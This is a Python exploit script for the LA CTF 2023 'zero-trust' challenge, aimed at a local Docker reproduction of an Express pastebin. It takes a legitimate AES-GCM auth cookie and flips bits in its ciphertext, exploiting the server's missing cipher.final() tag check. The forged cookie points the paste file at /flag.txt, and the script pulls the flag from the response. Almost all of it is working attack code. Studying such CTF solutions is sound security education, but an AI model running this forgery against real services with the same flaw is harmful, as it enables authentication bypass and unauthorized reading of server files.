#!/usr/bin/env python3
"""
LA CTF 2023 - zero-trust (local reproduction / educational exploit)
-------------------------------------------------------------------
Challenge: Express "pastebin" service. The `auth` cookie is
    base64(iv) . base64(authTag) . base64(ciphertext)
where ciphertext is AES-256-GCM(JSON.stringify({tmpfile: "/tmp/pastestore/<32 hex>"})).

Root cause: index.js decrypts with createDecipheriv("aes-256-gcm", ...) and calls
cipher.update(ct), but NEVER calls cipher.final(). In Node.js, GCM tag
verification happens in final(); without it, the cipher behaves like a malleable
CTR keystream and the attacker can flip arbitrary bits of the plaintext.

The known plaintext prefix is 28 bytes:
    {"tmpfile":"/tmp/pastestore/      (28 bytes)
Unknown suffix is 32 random hex characters + `"}` (34 bytes).

We forge the 28-byte prefix into:
    {"tmpfile":"/flag.txt","x":"      (28 bytes)
The unknown 32-byte suffix is untouched and becomes the value of "x", so the
resulting 62-byte plaintext is valid JSON pointing tmpfile at /flag.txt.

Usage (only against the local Docker reproduction in this project):
    python solve_zero_trust.py --url http://127.0.0.1:8080 --output-html out.html
"""
import argparse
import base64
import json
import re
import sys
import urllib.parse

import requests

PLAIN_LEN = 62
ORIG_PREFIX = b'{"tmpfile":"/tmp/pastestore/'   # 28 bytes, fully known
ORIG_PREFIX_LEN = len(ORIG_PREFIX)


def b64d(segment: str) -> bytes:
    """Cookie values are URL-encoded by Express (res.cookie uses encodeURIComponent)."""
    return base64.b64decode(urllib.parse.unquote(segment))


def b64e(raw: bytes) -> str:
    return base64.b64encode(raw).decode("ascii")


def build_known_plaintext() -> bytes:
    # Random filename is represented by 32 'a' placeholders; only positions
    # before byte 28 are used in the XOR diff, so placeholders never matter.
    return ORIG_PREFIX + b"a" * 32 + b'"}'


def build_desired_plaintext(target_path: str) -> bytes:
    """
    Build a 62-byte JSON document whose known 28-byte prefix ends with an open
    JSON string. JSON syntax after the path: ","<key>":"<value...>
    For a path of length p, key length k must satisfy: 12 + p + 6 + k = 28,
    i.e. p + k = 10. /flag.txt has length 9, so key is 1 char ("x").
    """
    p = target_path.encode("utf-8")
    if len(p) > 10:
        raise SystemExit(
            f"target path {target_path!r} is {len(p)} bytes; this single-cookie "
            "attack can address paths of at most 10 bytes (prefix alignment)."
        )
    key = "k" * (10 - len(p)) if 10 - len(p) > 0 else ""
    prefix = b'{"tmpfile":"' + p + b'","' + key.encode() + b'":"'
    if len(prefix) != ORIG_PREFIX_LEN:
        raise SystemExit(f"internal error: prefix length {len(prefix)} != 28")
    return prefix + b"a" * 32 + b'"}'
    # placeholder suffix above is not used for XOR; kept only to show length.


def xor_bytes(*buffers: bytes) -> bytes:
    return bytes([a ^ b ^ c for a, b, c in zip(*buffers)])


def extract_textarea(html: str) -> str:
    m = re.search(r'<textarea name="content">(.*?)</textarea>', html, re.S)
    return m.group(1) if m else "(no textarea found)"


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8080")
    ap.add_argument("--target", default="/flag.txt")
    ap.add_argument("--output-html", default="")
    ap.add_argument("--save-cookie", default="", help="write forged cookie value to a file (for browser screenshot)")
    ap.add_argument("--quiet", action="store_true")
    args = ap.parse_args()

    s = requests.Session()
    # 1) First request: server has no valid cookie, so makeAuth() runs and sends
    #    a fresh legitimate cookie (a known-plaintext / chosen-ciphertext oracle).
    r = s.get(args.url.rstrip("/") + "/", timeout=10)
    raw_cookie = s.cookies.get("auth")
    if not raw_cookie:
        print("[-] No auth cookie received:", r.status_code, r.text[:200])
        return 1

    parts = raw_cookie.split(".")
    if len(parts) != 3:
        print("[-] Unexpected cookie format:", raw_cookie[:120])
        return 1
    iv, tag, ct = (b64d(x) for x in parts)

    if not args.quiet:
        print("[*] Target URL        :", args.url)
        print("[*] Cookie format      : base64(iv).base64(tag).base64(ct)")
        print(f"[*] iv={len(iv)} bytes, tag={len(tag)} bytes, ct={len(ct)} bytes")
        print(f"[*] ciphertext (b64)   : {b64e(ct)}")

    if len(ct) != PLAIN_LEN:
        print(f"[-] Expected {PLAIN_LEN}-byte ciphertext, got {len(ct)}")
        return 1

    cur = build_known_plaintext()
    des = build_desired_plaintext(args.target)[:PLAIN_LEN]
    assert len(cur) == len(des) == len(ct) == PLAIN_LEN

    # 2) AES-GCM uses CTR mode for confidentiality: C = P XOR keystream.
    #    Keeping iv and tag unchanged and XOR-ing the ciphertext with
    #    (cur XOR des) yields a ciphertext that decrypts to des, because
    #    C' = C XOR cur XOR des = (P XOR cur) XOR des.
    forged_ct = xor_bytes(cur, des, ct)

    # Show exactly which bytes changed (only bytes 12..27 of the 62-byte block).
    changed = [i for i, (a, b) in enumerate(zip(ct, forged_ct)) if a != b]
    if not args.quiet:
        print("[*] Known plaintext    :", cur[:ORIG_PREFIX_LEN].decode() + "<32 hex>\"}")
        print("[*] Desired plaintext  :", des[:ORIG_PREFIX_LEN].decode() + "<32 hex>\"}")
        print(f"[*] Ciphertext bytes changed: {len(changed)} "
              f"(offsets {changed[0]}..{changed[-1]})")
        print("[*] Forged ct (b64)    :", b64e(forged_ct))

    forged_cookie = ".".join(b64e(x) for x in (iv, tag, forged_ct))
    if args.save_cookie:
        with open(args.save_cookie, "w", encoding="ascii") as f:
            f.write(forged_cookie)

    # 3) Send forged cookie. Because cipher.final() is never called server-side,
    #    the auth tag is not verified; JSON.parse(cipher.update(ct)) succeeds.
    s2 = requests.Session()
    s2.cookies.set("auth", forged_cookie)
    r2 = s2.get(args.url.rstrip("/") + "/", timeout=10)

    content = extract_textarea(r2.text)
    if not args.quiet:
        print(f"[*] HTTP status       : {r2.status_code}")
        print("[*] Server response textarea content:")
        print("    " + content.replace("\n", "\n    "))

    if args.output_html:
        with open(args.output_html, "w", encoding="utf-8") as f:
            f.write(r2.text)
        if not args.quiet:
            print(f"[*] Saved response HTML to {args.output_html}")

    m = re.search(r"(lactf\{[^}]+\})", content)
    if m:
        print(f"[+] FLAG: {m.group(1)}")
        return 0
    print("[-] Flag not found in response (server may be patched).")
    return 2


if __name__ == "__main__":
    sys.exit(main())
